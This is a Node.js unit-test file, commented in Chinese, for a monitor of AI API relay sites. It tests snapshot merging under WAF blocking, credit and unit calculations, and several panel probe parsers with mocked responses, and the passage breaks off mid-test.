#!/usr/bin/env node
/**
 * 零依赖单测：node scripts/test.mjs
 * 盯的是线上真实踩过的坑——CI 机房 IP 被 Cloudflare 拦时，页面不能退化成「异常 + 无数据」。
 */
import assert from 'node:assert/strict';
import { readFile, writeFile, mkdtemp, mkdir, readdir, rm } from 'node:fs/promises';
import { spawnSync } from 'node:child_process';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { mergeSnapshot, meaningful } from './lib/merge.mjs';
import { pickPreferred, staleHours, STALE_WARN_HOURS, blankSnapshot, looksFiltered, probeUrl, isHttpsUrl, fetchJson, describeFetchError } from './lib/newapi.mjs';
import { creditPlan, usd, firstDayLabel, breakdown, perDay, auditCredits, usdTotals, othersNote, formatTokenCount } from './lib/credits.mjs';
import { PANELS, probeSite } from './lib/panels.mjs';
import { diffSite, diffSnapshots, majorOnly, priceLabel } from './lib/diff.mjs';
import { appendSample, compact, uptime, byDay, coverage, ciBaseline, EMPTY_HISTORY } from './lib/history.mjs';
import { groupByDay, renderAtom, summarize, icon } from './lib/changelog.mjs';
import { renderSitePage } from './lib/render-site-page.mjs';
import { renderComparePage, renderStatusPage, renderChangelogPage, estimateTurns } from './lib/render-aux-pages.mjs';
import { renderHtml } from './lib/render-html.mjs';
import { esc, htmlCellText, htmlLinkify } from './lib/layout.mjs';
import { renderReadme, listedBadge } from './lib/render-readme.mjs';

const overviewTables = (md) => [...md.matchAll(/<table width="100%">[\s\S]*?<\/table>/g)].map((m) => m[0]);
const overviewBlocks = (md) => [...md.matchAll(/<tbody>[\s\S]*?<\/tbody>/g)].map((m) => m[0]);
const blockSiteName = (block) => block.match(/<td><b>([^<]+)<\/b>/)?.[1] ?? '';
const findSiteBlock = (md, name) => overviewBlocks(md).find((b) => blockSiteName(b) === name);

function assertValidOverviewTable(tableHtml, label = 'overview table') {
  const thCount = (tableHtml.match(/<th\b/g) ?? []).length;
  assert.equal(thCount, 4, `${label}: 表头应为 4 列`);
  const bodies = [...tableHtml.matchAll(/<tbody>([\s\S]*?)<\/tbody>/g)].map((m) => m[1]);
  assert.ok(bodies.length > 0, `${label}: 至少应有 1 个站点`);
  for (const body of bodies) {
    const trs = [...body.matchAll(/<tr\b[^>]*>([\s\S]*?)<\/tr>/g)].map((m) => m[1]);
    assert.ok(trs.length === 1 || trs.length === 2, `${label}: 每站应为 1 行主行 + 可选 1 行通栏说明`);
    const mainTds = (trs[0].match(/<td\b/g) ?? []).length;
    assert.equal(mainTds, thCount, `${label}: 主行列数应与表头一致`);
    if (trs[1]) assert.match(trs[1], /<td colspan="4">/, `${label}: 通栏说明行应为 colspan="4"`);
  }
  return bodies;
}
import { SEARCH_FAQ, plainFaq, faqHtml, faqMarkdown } from './lib/faq.mjs';
import { renderLlmsTxt } from './lib/render-llms.mjs';
import { validKey, keyFile, sitemapUrls, indexNowPayload } from './lib/indexnow.mjs';
import { signupRoute, acceptsNew, signupProbeUrl } from './lib/signup.mjs';
import { isArchived, activeSites, archivedSites, archivedAt, archivedReason } from './lib/archived.mjs';
import { BOARDS, BOARD_META, BOARD_COMPARE_ROWS, siteBoard, splitBoards, boardOrderedSites, nonEmptyBoardGroups, auditBoards } from './lib/boards.mjs';
import { telegramText } from './lib/telegram.mjs';
import { subscriptionPlan, renderSubscription } from './lib/subscription.mjs';
import { LANGUAGES, TRANSLATED_LANGUAGES, language, languageNav } from './lib/locales.mjs';
import { validateCatalog, interpolate, renderLocalizedReadme, renderLocalizedHome, renderLocalizedSite } from './lib/render-localized.mjs';
import { communityReadme, communityBanner } from './lib/community.mjs';
import { pickRatings, reviewOf } from './lib/ratings.mjs';
import {
  DUPLICATE_MUSE_COMMENT,
  REDACT_TITLE,
  evaluateIssue,
  isBlockedLogin,
  matchesMuseInviteSpam,
} from './lib/issue-guard.mjs';
import {
  cleanText,
  sanitizeModelName,
  sanitizeProtocol,
  sanitizeDate,
  safeModelValue,
  escapeBashDoubleQuoted,
  escapeBashSingleQuoted,
  escapePowerShellDoubleQuoted,
  escapeTomlString,
  escapeTomlKey,
  escapePythonString,
  escapeMdCode,
  formatGithubOutput,
} from './lib/sanitize.mjs';

let passed = 0;
function test(name, fn) {
  try {
    fn();
    passed += 1;
    console.log(`  ✔ ${name}`);
  } catch (err) {
    console.error(`  ✘ ${name}\n    ${err.message}`);
    process.exitCode = 1;
  }
}

const HOUR = 3_600_000;
const iso = (msAgo) => new Date(Date.now() - msAgo).toISOString();

const OLD_GOOD = {
  id: 'agentrouter',
  checkedAt: iso(6 * HOUR),
  apiOk: true,
  pricingOk: true,
  latencyMs: 378,
  error: null,
  systemName: 'Agent Router',
  version: 'init-20260820-c6931bb5',
  registerOpen: true,
  checkinEnabled: null,
  loginMethods: ['GitHub', 'LinuxDO'],
  quotaPerUnit: 500000,
  inviteeBonusUsd: 50,
  inviterBonusUsd: 150,
  announcements: [{ id: 1, date: '2026-08-20', text: '公告' }],
  models: [{ name: 'claude-opus-4-8' }, { name: 'claude-opus-5' }, { name: 'gpt-5.6-sol' }],
  modelsSource: 'public-api',
  signup: { status: 200, ok: true, ms: 300 },
  mirrors: [{ homeUrl: 'https://ps.air-outer.com', online: true }],
  defaults: { claude: 'claude-opus-5', openai: 'gpt-5.6-sol' },
  online: true,
};

/** 模拟 Cloudflare 挑战：HTTP 200 但不是 JSON，于是所有内容字段都是空的 */
const FRESH_BLOCKED = {
  id: 'agentrouter',
  checkedAt: iso(0),
  apiOk: false,
  pricingOk: false,
  latencyMs: 1219,
  error: 'invalid json',
  systemName: null,
  version: null,
  registerOpen: null,
  checkinEnabled: null,
  loginMethods: [],
  quotaPerUnit: null,
  inviteeBonusUsd: null,
  inviterBonusUsd: null,
  announcements: [],
  models: [],
  modelsSource: 'login-required',
  defaults: { claude: null, openai: null },
  signup: { status: 200, ok: true, ms: 412 },
  mirrors: [{ homeUrl: 'https://ps.air-outer.com', online: false }],
};

console.log('mergeSnapshot：接口被拦时保住已知数据');
{
  const m = mergeSnapshot(FRESH_BLOCKED, OLD_GOOD);
  test('站名 / 版本 / 邀请额度 沿用旧值，不会变成 null', () => {
    assert.equal(m.systemName, 'Agent Router');
    assert.equal(m.version, 'init-20260820-c6931bb5');
    assert.equal(m.inviteeBonusUsd, 50);
    assert.equal(m.inviterBonusUsd, 150);
    assert.deepEqual(m.loginMethods, ['GitHub', 'LinuxDO']);
  });
  test('模型清单沿用旧值并标注 cached', () => {
    assert.equal(m.models.length, 3);
    assert.equal(m.modelsSource, 'cached');
  });
  test('默认模型按合并后的清单重算（版本最新的赢）', () => {
    assert.equal(m.defaults.claude, 'claude-opus-5');
    assert.equal(m.defaults.openai, 'gpt-5.6-sol');
  });
  test('注册页 200 → 仍算在线，不显示「异常」', () => {
    assert.equal(m.online, true);
  });
  test('探测元信息用本次的真实结果', () => {
    assert.equal(m.apiOk, false);
    assert.equal(m.error, 'invalid json');
    assert.equal(m.latencyMs, 1219);
    assert.equal(m.checkedAt, FRESH_BLOCKED.checkedAt);
    assert.equal(m.mirrors[0].online, false);
  });
  test('标记 dataStale + staleFrom 指向旧快照时间', () => {
    assert.equal(m.dataStale, true);
    assert.equal(m.staleFrom, OLD_GOOD.checkedAt);
    assert.ok(m.staleFields.includes('systemName') && m.staleFields.includes('models'));
  });
  test('6 小时内的快照不在页面上报警', () => {
    assert.equal(staleHours(m), null);
  });
  test(`超过 ${STALE_WARN_HOURS} 小时才报警，并给出小时数`, () => {
    const long = mergeSnapshot(FRESH_BLOCKED, { ...OLD_GOOD, checkedAt: iso(72 * HOUR) });
    assert.equal(staleHours(long), 72);
  });
}

console.log('mergeSnapshot：其它路径');
test('抓取成功时新值覆盖旧值，且不标 stale', () => {
  const fresh = { ...OLD_GOOD, checkedAt: iso(0), systemName: 'Agent Router 2', inviteeBonusUsd: 30, models: [{ name: 'claude-opus-5' }] };
  const m = mergeSnapshot(fresh, OLD_GOOD);
  assert.equal(m.systemName, 'Agent Router 2');
  assert.equal(m.inviteeBonusUsd, 30);
  assert.equal(m.models.length, 1);
  assert.equal(m.modelsSource, 'public-api');
  assert.equal(m.dataStale, false);
  assert.equal(m.staleFrom, null);
});
test('status 通了但 pricing 被拦：模型沿用旧值，站名用新值', () => {
  const fresh = { ...FRESH_BLOCKED, apiOk: true, error: null, systemName: 'Agent Router', inviteeBonusUsd: 50 };
  const m = mergeSnapshot(fresh, OLD_GOOD);
  assert.equal(m.online, true);
  assert.equal(m.models.length, 3);
  assert.equal(m.modelsSource, 'cached');
  assert.equal(m.dataStale, true);
});
test('首次抓取（没有旧快照）不会因为 old 缺失而炸', () => {
  const m = mergeSnapshot(FRESH_BLOCKED, undefined);
  assert.equal(m.systemName, null);
  assert.equal(m.models.length, 0);
  assert.equal(m.dataStale, false);
  assert.equal(m.defaults.claude, null);
  assert.equal(m.online, true); // 注册页可访问
});
test('注册页也不通 → 如实标记异常', () => {
  const m = mergeSnapshot({ ...FRESH_BLOCKED, signup: { status: 0, ok: false, ms: 20000, error: 'timeout' } }, OLD_GOOD);
  assert.equal(m.online, false);
  assert.equal(m.probeBlocked, false);
});

console.log('mergeSnapshot：区分「被 WAF 拦」和「站点真挂了」');
/** CI 机房 IP 的典型样子：接口和注册页一起吃 403，本机访问同一个域名全是 200 */
const ALL_403 = { ...FRESH_BLOCKED, error: 'HTTP 403', signup: { status: 403, ok: false, ms: 210 } };

test('整站 403 且上次是在线的 → 仍算在线，标 probeBlocked', () => {
  const m = mergeSnapshot(ALL_403, OLD_GOOD);
  assert.equal(m.online, true);
  assert.equal(m.probeBlocked, true);
  assert.equal(m.systemName, 'Agent Router'); // 数据照旧沿用
  assert.equal(m.dataStale, true);
});
test('429 / 503 / 挑战页同样按被拦处理', () => {
  for (const [error, signup] of [
    ['HTTP 429', { status: 429, ok: false, ms: 90 }],
    ['HTTP 503', { status: 503, ok: false, ms: 90 }],
    ['invalid json', { status: 200, ok: false, ms: 90, error: 'invalid json' }],
  ]) {
    const m = mergeSnapshot({ ...ALL_403, error, signup }, OLD_GOOD);
    assert.equal(m.online, true, error);
    assert.equal(m.probeBlocked, true, error);
  }
});
test('超时 / 连不上 / 502 是真下线，不许拿「可能被拦」兜底', () => {
  for (const [error, signup] of [
    ['timeout', { status: 0, ok: false, ms: 20000, error: 'timeout' }],
    ['HTTP 502', { status: 502, ok: false, ms: 90 }],
    ['HTTP 404', { status: 404, ok: false, ms: 90 }],
  ]) {
    const m = mergeSnapshot({ ...ALL_403, error, signup }, OLD_GOOD);
    assert.equal(m.online, false, error);
    assert.equal(m.probeBlocked, false, error);
  }
});
test('接口被拦但注册页超时 → 混着算真下线', () => {
  const m = mergeSnapshot({ ...ALL_403, signup: { status: 0, ok: false, ms: 20000, error: 'timeout' } }, OLD_GOOD);
  assert.equal(m.online, false);
  assert.equal(m.probeBlocked, false);
});
test('旧快照超过 48 小时还是只有 403 → 不再兜底，如实标异常', () => {
  const m = mergeSnapshot(ALL_403, { ...OLD_GOOD, checkedAt: iso(72 * HOUR) });
  assert.equal(m.online, false);
  assert.equal(m.probeBlocked, false);
});
test('连续被拦：staleFrom 粘在最后一次成功的时间，不跟着 checkedAt 往后跑', () => {
  const once = mergeSnapshot(ALL_403, OLD_GOOD);
  const twice = mergeSnapshot({ ...ALL_403, checkedAt: iso(0) }, once);
  assert.equal(once.staleFrom, OLD_GOOD.checkedAt);
  assert.equal(twice.staleFrom, OLD_GOOD.checkedAt);
  assert.equal(twice.online, true);
});
test('连续被拦超过 48 小时（checkedAt 每次都在刷新）→ 依旧会翻成异常', () => {
  const blockedLong = { ...OLD_GOOD, checkedAt: iso(0), online: true, staleFrom: iso(60 * HOUR), dataStale: true };
  const m = mergeSnapshot(ALL_403, blockedLong);
  assert.equal(m.online, false);
  assert.equal(m.probeBlocked, false);
  assert.equal(staleHours(m), 60);
});
test('从没成功过的站点被 403 → 没有「上次在线」可沿用，标异常', () => {
  const m = mergeSnapshot(ALL_403, undefined);
  assert.equal(m.online, false);
  assert.equal(m.probeBlocked, false);
});
test('本次探通了就不该标 probeBlocked', () => {
  assert.equal(mergeSnapshot(FRESH_BLOCKED, OLD_GOOD).probeBlocked, false); // 注册页 200
  assert.equal(mergeSnapshot({ ...OLD_GOOD, checkedAt: iso(0) }, OLD_GOOD).probeBlocked, false);
});
test('looksFiltered 只认「服务器答话了但把我们拦了」', () => {
  for (const r of [{ status: 403 }, { status: 429 }, { status: 451 }, { status: 503 }, { status: 200, error: 'invalid json' }]) {
    assert.equal(looksFiltered(r), true, JSON.stringify(r));
  }
  for (const r of [null, { ok: true, status: 200 }, { status: 0, error: 'timeout' }, { status: 502 }, { status: 404 }]) {
    assert.equal(looksFiltered(r), false, JSON.stringify(r));
  }
});

console.log('额度口径 creditPlan');
const AR = { id: 'agentrouter', name: 'AgentRouter', credits: { signup: 100, invite: 50, dailyCheckin: 25, approx: false } };
const JD = { id: 'justdowork', name: 'JustDoWork', credits: { signup: 70, invite: null, dailyCheckin: 22, approx: true } };
const RC = { id: 'rawchat', name: 'RawChat 公益站', credits: { signup: null, invite: null, dailyCheckin: null, dailyQuota: 50 } };

test('AgentRouter：100 注册 + 50 邀请 + 25 签到 = 首日 175', () => {
  const p = creditPlan(AR, OLD_GOOD);
  assert.equal(p.base, 150);
  assert.equal(p.firstDay, 175);
  assert.equal(usd(p.firstDay, p.approx), '$175');
  assert.equal(breakdown(p), '注册 $100 + 本页邀请 $50 + 首签 $25');
});
test('AgentRouter：登记的邀请额度与接口实测 $50 一致', () => {
  const p = creditPlan(AR, OLD_GOOD);
  assert.equal(p.apiInvite, 50);
  assert.equal(p.invite, p.apiInvite);
  assert.deepEqual(auditCredits([AR], { sites: [OLD_GOOD] }), []);
});
test('JustDoWork：70 + 约 22 = 首日约 92，带 ≈ 前缀', () => {
  const p = creditPlan(JD, { id: 'justdowork' });
  assert.equal(p.firstDay, 92);
  assert.equal(usd(p.firstDay, p.approx), '≈$92');
  assert.equal(breakdown(p), '注册 $70 + 首签 ≈$22');
});
test('接口把邀请额度改了 → auditCredits 告警，提醒更新登记值', () => {
  const w = auditCredits([AR], { sites: [{ ...OLD_GOOD, inviteeBonusUsd: 30 }] });
  assert.equal(w.length, 1);
  assert.match(w[0], /登记邀请额度 \$50.*返回 \$30/);
});
test('AgentRouter：签到额度是累积的，措辞是「首签」而不是「重置」', () => {
  const p = creditPlan(AR, OLD_GOOD);
  assert.equal(p.resets, false);
  assert.equal(perDay(p), '$25/天');
});
test('RawChat：每日重置额度池 $50 → 首日 $50，且说明不累积', () => {
  const p = creditPlan(RC, null);
  assert.equal(p.firstDay, 50);
  assert.equal(p.daily, 50);
  assert.equal(p.resets, true);
  assert.equal(p.base, null);
  assert.equal(perDay(p), '$50/天（重置）');
  assert.equal(breakdown(p), '每日额度池 $50（每天重置，不累积）');
});
test('dailyCheckin 与 dailyQuota 同时填 → 按签到算并告警', () => {
  const both = { id: 'both', name: 'Both', credits: { signup: 10, dailyCheckin: 5, dailyQuota: 50 } };
  const p = creditPlan(both, null);
  assert.equal(p.daily, 5);
  assert.equal(p.resets, false);
  assert.match(auditCredits([both], { sites: [] }).join(''), /口径不同/);
});
test('没填 credits 的站点不炸，只告警', () => {
  const p = creditPlan({ id: 'x', name: 'X' }, null);
  assert.equal(p.firstDay, null);
  assert.equal(usd(p.firstDay), null);
  assert.equal(breakdown(p), null);
  assert.equal(perDay(p), null);
  assert.equal(auditCredits([{ id: 'x', name: 'X' }], { sites: [] }).length, 1);
});

console.log('计价单位：积分站不能被当成美元站');
const MX = { id: 'matrix', name: 'Matrix', credits: { signup: null, invite: 600, dailyCheckin: null, approx: false, unit: 'point' } };

test('Matrix：600 积分按积分显示，绝不擅自加 $', () => {
  const p = creditPlan(MX, null);
  assert.equal(p.unit, 'point');
  assert.equal(p.firstDay, 600);
  assert.equal(usd(p.firstDay, p.approx, p.unit), '600 积分');
  assert.equal(breakdown(p), '本页邀请 600 积分');
  assert.equal(perDay(p), null); // 没有签到、也没有每日额度池
});
test('sources 数出首日额度由几笔钱凑成，只有一笔时页面不重复说构成', () => {
  assert.equal(creditPlan(AR, OLD_GOOD).sources, 3);
  assert.equal(creditPlan(JD, null).sources, 2);
  assert.equal(creditPlan(RC, null).sources, 1);
  assert.equal(creditPlan(MX, null).sources, 1);
  assert.equal(creditPlan({ id: 'x', name: 'X' }, null).sources, 0);
});
test('跨站合计只算美元站，积分站单独说一句', () => {
  const plans = [creditPlan(AR, OLD_GOOD), creditPlan(JD, null), creditPlan(RC, null), creditPlan(MX, null)];
  const t = usdTotals(plans);
  assert.equal(t.count, 3);
  assert.equal(t.best, 175);
  assert.equal(t.total, 175 + 92 + 50);
  assert.equal(t.resetting, true);
  assert.equal(t.others.length, 1);
  assert.equal(othersNote(t.others), 'Matrix 另发 600 积分');
  assert.equal(othersNote([]), null);
});
test('积分站不拿接口的美元邀请额度对账，避免误报', () => {
  assert.deepEqual(auditCredits([MX], { sites: [{ id: 'matrix', inviteeBonusUsd: 30 }] }), []);
});
test('未登记的单位原样后缀显示，并告警提醒补 UNITS', () => {
  const odd = { id: 'odd', name: 'Odd', credits: { signup: 5, unit: 'credit' } };
  assert.equal(usd(5, false, 'credit'), '5 credit');
  assert.match(auditCredits([odd], { sites: [] }).join(''), /不在已知单位/);
});
/** DoCode 的「刀」是站内计价单位：面板 price=0.02（1 元 = 50 刀），和 ¥7.3 ≈ $1 的站差两个数量级 */
const DC = { id: 'docode', name: 'DoCode', credits: { signup: 50, invite: 250, dailyCheckin: null, approx: false, unit: 'site-usd' } };

test('站内刀按「站内刀」显示，不加 $、不并进美元合计', () => {
  const p = creditPlan(DC, null);
  assert.equal(p.firstDay, 300);
  assert.equal(usd(p.firstDay, p.approx, p.unit), '300 站内刀');
  assert.equal(breakdown(p), '注册 50 站内刀 + 本页邀请 250 站内刀');
  const t = usdTotals([creditPlan(AR, OLD_GOOD), creditPlan(DC, null)]);
  assert.equal(t.count, 1);
  assert.equal(t.total, 175); // 300 站内刀不许加进来
  assert.equal(othersNote(t.others), 'DoCode 另发 300 站内刀');
  assert.deepEqual(auditCredits([DC], { sites: [] }), []); // 已登记的单位不该告警
});
test('新收录事件按站点自己的单位写额度，不硬拼 $', () => {
  const [ev] = diffSnapshots({ sites: [] }, { generatedAt: iso(0), sites: [{ id: 'docode' }] }, [DC]);
  assert.equal(ev.text, '新收录 DoCode：注册送 50 站内刀，邀请再加 250 站内刀');
});

console.log('vibe-code 面板（Codex 公益站，接口不是 New API）');
/** 2026-08-21 从 new.sharedchat.cc 实测抓到的返回体 */
const VC_SITE = { id: 'rawchat', panel: 'vibecode', statusApi: 'https://new.sharedchat.cc/frontend-api/getConfig' };
const VC_CONFIG = {
  code: 1,
  msg: 'success',
  data: { siteName: 'RawChat公益站', siteType: 'codex', isAuth: false, isAuthClaude: false, isAuthCodex: true, isAuthGemini: false },
};
const VC_LOGIN = {
  code: 1,
  msg: 'success',
  data: {
    notice: '  每日 0 点重置额度  ',
    isEnableRegister: true,
    isEnableMailRegister: true,
    isEnableGitHubLogin: false,
    isEnableLinuxDoLogin: false,
    siteName: 'RawChat公益站',
    backendVersion: '1.0.0.0',
  },
};
const vcFetch = (map) => async (url) => map[String(url)] ?? { ok: false, error: 'unreachable' };
const VC_OK = vcFetch({
  'https://new.sharedchat.cc/frontend-api/getConfig': { ok: true, status: 200, ms: 587, json: VC_CONFIG },
  'https://new.sharedchat.cc/frontend-api/getLoginConfig': { ok: true, status: 200, ms: 431, json: VC_LOGIN },
});
const VC_CLOSED = { ok: true, status: 200, ms: 300, json: { code: 0, msg: '该接口未接入公益站独立网关，旧转发链路已关闭', data: null } };

// 探测本身是异步的，先在顶层 await 出结果，断言保持同步，测试运行器就不用管 Promise
const vcGood = await probeSite(VC_SITE, VC_OK);
const vcClosed = await probeSite(VC_SITE, vcFetch({
  'https://new.sharedchat.cc/frontend-api/getConfig': VC_CLOSED,
  'https://new.sharedchat.cc/frontend-api/getLoginConfig': VC_CLOSED,
}));
const vcUnreachable = await probeSite(VC_SITE, vcFetch({}));

test('站名 / 版本 / 注册开关 / 登录方式 / 已开放服务 都取到了', () => {
  assert.equal(vcGood.apiOk, true);
  assert.equal(vcGood.error, null);
  assert.equal(vcGood.systemName, 'RawChat公益站');
  assert.equal(vcGood.version, '1.0.0.0');
  assert.equal(vcGood.registerOpen, true);
  assert.deepEqual(vcGood.loginMethods, ['邮箱']);
  assert.deepEqual(vcGood.services, ['Codex']);
  assert.equal(vcGood.latencyMs, 587);
});
test('站内公告取自 notice，模型清单为空且标注需登录', () => {
  assert.deepEqual(vcGood.announcements, [{ id: null, date: null, text: '每日 0 点重置额度' }]);
  assert.deepEqual(vcGood.models, []);
  assert.equal(vcGood.modelsSource, 'login-required');
});
test('快照字段集合与 New API 面板完全一致（否则 merge 会漏字段）', () => {
  assert.deepEqual(Object.keys(vcGood).sort(), Object.keys(blankSnapshot(VC_SITE, {})).sort());
});
test('HTTP 200 但 code=0（接口未开放）→ 不当数据用，如实报错', () => {
  assert.equal(vcClosed.apiOk, false);
  assert.match(vcClosed.error, /旧转发链路已关闭/);
  assert.equal(vcClosed.systemName, null);
  assert.deepEqual(vcClosed.services, []);
});
test('vibe-code 接口被拦时，也走同一套字段级合并保住旧数据', () => {
  const m = mergeSnapshot({ ...vcUnreachable, signup: { status: 200, ok: true, ms: 210 } }, vcGood);
  assert.equal(m.online, true);
  assert.equal(m.systemName, 'RawChat公益站');
  assert.deepEqual(m.services, ['Codex']);
  assert.equal(m.dataStale, true);
});
test('panel 缺省是 newapi，未知 panel 直接报错而不是静默出空页', () => {
  assert.equal(PANELS.newapi.name, 'probeNewApi');
  assert.equal(PANELS.vibecode.name, 'probeVibeCode');
  assert.equal(PANELS.matrix.name, 'probeMatrix');
  assert.throws(() => probeSite({ id: 'z', panel: 'nope' }), /未知的面板类型/);
});

console.log('matrix 面板（公开接口只有一个健康检查，其余一律不猜）');
/** 2026-08-26 从 matrix.mzsjai.com/api/health 实测抓到的返回体 */
const MX_SITE = { id: 'matrix', panel: 'matrix', statusApi: 'https://matrix.mzsjai.com/api/health' };
const MX_HEALTH = { status: 'ok', timestamp: '2026-08-26T11:19:00.504Z' };
const mxFetch = (res) => async (url) => (String(url) === MX_SITE.statusApi ? res : { ok: false, error: 'unreachable' });

const mxGood = await probeSite(MX_SITE, mxFetch({ ok: true, status: 200, ms: 264, json: MX_HEALTH }));
const mxDegraded = await probeSite(MX_SITE, mxFetch({ ok: true, status: 200, ms: 311, json: { status: 'degraded' } }));
const mxNoField = await probeSite(MX_SITE, mxFetch({ ok: true, status: 200, ms: 120, json: { hello: 1 } }));
const mxDown = await probeSite(MX_SITE, mxFetch({ ok: false, status: 0, ms: 20_000, error: 'timeout' }));

test('health 返回 status=ok → apiOk，延迟如实记录', () => {
  assert.equal(mxGood.apiOk, true);
  assert.equal(mxGood.error, null);
  assert.equal(mxGood.latencyMs, 264);
});
test('接口给不出的字段一律留空，不从 sites.json 倒灌假装是探测结果', () => {
  assert.equal(mxGood.systemName, null);
  assert.equal(mxGood.version, null);
  assert.equal(mxGood.registerOpen, null);
  assert.equal(mxGood.checkinEnabled, null);
  assert.equal(mxGood.inviteeBonusUsd, null);
  assert.deepEqual(mxGood.loginMethods, []);
  assert.deepEqual(mxGood.models, []);
  assert.equal(mxGood.modelsSource, 'login-required');
  assert.equal(mxGood.pricingOk, false);
});
test('后端自报 degraded / 缺 status 字段 → 不当在线用，原因写进 error', () => {
  assert.equal(mxDegraded.apiOk, false);
  assert.match(mxDegraded.error, /degraded/);
  assert.equal(mxNoField.apiOk, false);
  assert.match(mxNoField.error, /没有 status 字段/);
});
test('连不上就是连不上，错误原样带出来', () => {
  assert.equal(mxDown.apiOk, false);
  assert.equal(mxDown.error, 'timeout');
  assert.equal(mxDown.latencyMs, 20_000);
});
test('matrix 快照字段集合与 New API 面板完全一致（否则 merge 会漏字段）', () => {
  assert.deepEqual(Object.keys(mxGood).sort(), Object.keys(blankSnapshot(MX_SITE, {})).sort());
});
test('health 挂了但注册页 200 → 页面仍算在线，不误报异常', () => {
  const m = mergeSnapshot({ ...mxDown, signup: { status: 200, ok: true, ms: 180 } }, mxGood);
  assert.equal(m.online, true);
  assert.equal(m.apiOk, false);
  assert.equal(m.error, 'timeout');
});

console.log('sub2api 面板（读公开的 /api/v1/settings/public）');
/**
 * 2026-10-20 从 happycodeai.com 实测抓到的返回体（只留探测会读的字段，
 * 完整响应里还有协议长文、邮箱白名单、自定义菜单等，探测一概不碰）。
 */
const S2_SITE = { id: 'happycode', panel: 'sub2api', statusApi: 'https://happycodeai.com/api/v1/settings/public' };
const S2_SETTINGS = {
  code: 0,
  message: 'success',
  data: {
    registration_enabled: true,
    email_verify_enabled: true,
    turnstile_enabled: false,
    site_name: 'Happy Code',
    version: '0.0.103',
    payment_enabled: true,
    dingtalk_oauth_enabled: false,
    linuxdo_oauth_enabled: false,
    wechat_oauth_enabled: false,
    oidc_oauth_enabled: true,
    oidc_oauth_provider_name: 'NodeLoc',
    github_oauth_enabled: false,
    google_oauth_enabled: false,
    passkey_enabled: false,
  },
};
const s2Fetch = (res) => async (url) => (String(url) === S2_SITE.statusApi ? res : { ok: false, error: 'unreachable' });

const s2Good = await probeSite(S2_SITE, s2Fetch({ ok: true, status: 200, ms: 187, json: S2_SETTINGS }));
const s2BizError = await probeSite(S2_SITE, s2Fetch({ ok: true, status: 200, ms: 150, json: { code: 500, message: 'internal error', data: null } }));
const s2Down = await probeSite(S2_SITE, s2Fetch({ ok: false, status: 0, ms: 20_000, error: 'timeout' }));

test('站名 / 版本 / 注册开关 / 登录方式 / 充值开关 都取到了', () => {
  assert.equal(s2Good.apiOk, true);
  assert.equal(s2Good.error, null);
  assert.equal(s2Good.systemName, 'Happy Code');
  assert.equal(s2Good.version, '0.0.103');
  assert.equal(s2Good.registerOpen, true);
  assert.equal(s2Good.passwordRegister, true); // 内建邮箱 + 密码表单跟着 registration_enabled 走
  assert.equal(s2Good.topupEnabled, true);
  assert.deepEqual(s2Good.loginMethods, ['OIDC（NodeLoc）', '账号密码']);
  assert.equal(s2Good.latencyMs, 187);
});
test('接口给不出的字段一律留空，不拿 settings 里没有的东西充数', () => {
  assert.equal(s2Good.checkinEnabled, null);
  assert.equal(s2Good.inviteeBonusUsd, null);
  assert.deepEqual(s2Good.models, []);
  assert.equal(s2Good.modelsSource, 'login-required');
  assert.equal(s2Good.pricingOk, false);
});
test('HTTP 200 但 code 非 0（vibecode 同款口径）→ 不当数据用，如实报错', () => {
  assert.equal(s2BizError.apiOk, false);
  assert.match(s2BizError.error, /code=500/);
  assert.equal(s2BizError.systemName, null);
});
test('连不上就是连不上，错误原样带出来', () => {
  assert.equal(s2Down.apiOk, false);
  assert.equal(s2Down.error, 'timeout');
});
test('sub2api 快照字段集合与 New API 面板完全一致（否则 merge 会漏字段）', () => {
  assert.deepEqual(Object.keys(s2Good).sort(), Object.keys(blankSnapshot(S2_SITE, {})).sort());
});
test('panel 注册表里有 sub2api，缺省仍是 newapi', () => {
  assert.equal(PANELS.sub2api.name, 'probeSub2Api');
});
for (const data of [undefined, null, [], 'invalid']) {
  const snapshot = await probeSite(S2_SITE, s2Fetch({ ok: true, status: 200, json: { code: 0, data } }));
  test(`sub2api 配置结构无效（${JSON.stringify(data)}）时不接受数据`, () => {
    assert.equal(snapshot.apiOk, false);
    assert.equal(snapshot.registerOpen, null);
    assert.ok(snapshot.error);
  });
}
const s2Closed = await probeSite(S2_SITE, s2Fetch({ ok: true, status: 200, json: {
  ...S2_SETTINGS, data: { ...S2_SETTINGS.data, registration_enabled: false },
} }));
test('sub2api 关闭注册总闸时，即使 NodeLoc 开启也不声称可以注册', () => {
  assert.equal(s2Closed.registerOpen, false);
  assert.equal(s2Closed.passwordRegister, false);
  assert.equal(signupRoute(s2Closed).state, 'closed');
});

console.log('relay 面板（robots 禁 /api，只能探中转口或落地页）');
/**
 * 2026-09-01 实测：api.cheapcodex.online 的 robots.txt 是 Allow: / + Disallow: /api，
 * 面板接口按规矩不碰；robots 放行的 /v1/models 不带 key 必然回 401：
 *   {"code":"API_KEY_REQUIRED","message":"API key is required in Authorization header (Bearer scheme), …"}
 * probeUrl 只给 { status, ok, ms }，看不到 body——所以口径就是「401 = 活着且要鉴权」。
 */
const RL_SITE = { id: 'cheapcodex', panel: 'relay', statusApi: 'https://api.cheapcodex.online/v1/models' };
const rlFetch = (res) => async (url) => (String(url) === RL_SITE.statusApi ? res : { status: 0, ok: false, error: 'unreachable' });

const rlKeyRequired = await probeSite(RL_SITE, rlFetch({ status: 401, ok: false, ms: 233, attempts: 1 }));
const rlOpen = await probeSite(RL_SITE, rlFetch({ status: 200, ok: true, ms: 180, attempts: 1 }));
const rl500 = await probeSite(RL_SITE, rlFetch({ status: 500, ok: false, ms: 90, attempts: 1 }));
const rlDown = await probeSite(RL_SITE, rlFetch({ status: 0, ok: false, ms: 20_000, error: 'timeout', attempts: 3 }));
const rlBlocked = await probeSite(RL_SITE, rlFetch({ status: 403, ok: false, ms: 140, attempts: 1 }));

test('401 是中转口的预期答案，算活着而不是算失败', () => {
  assert.equal(rlKeyRequired.apiOk, true);
  assert.equal(rlKeyRequired.error, null);
  assert.equal(rlKeyRequired.latencyMs, 233);
  assert.equal(rlOpen.apiOk, true);
});
test('relay 探到的东西只有「活着 + 延迟」，其余字段一律留空', () => {
  assert.equal(rlKeyRequired.systemName, null);
  assert.equal(rlKeyRequired.version, null);
  assert.equal(rlKeyRequired.registerOpen, null);
  assert.equal(rlKeyRequired.checkinEnabled, null);
  assert.equal(rlKeyRequired.inviteeBonusUsd, null);
  assert.deepEqual(rlKeyRequired.models, []);
  assert.equal(rlKeyRequired.modelsSource, 'login-required');
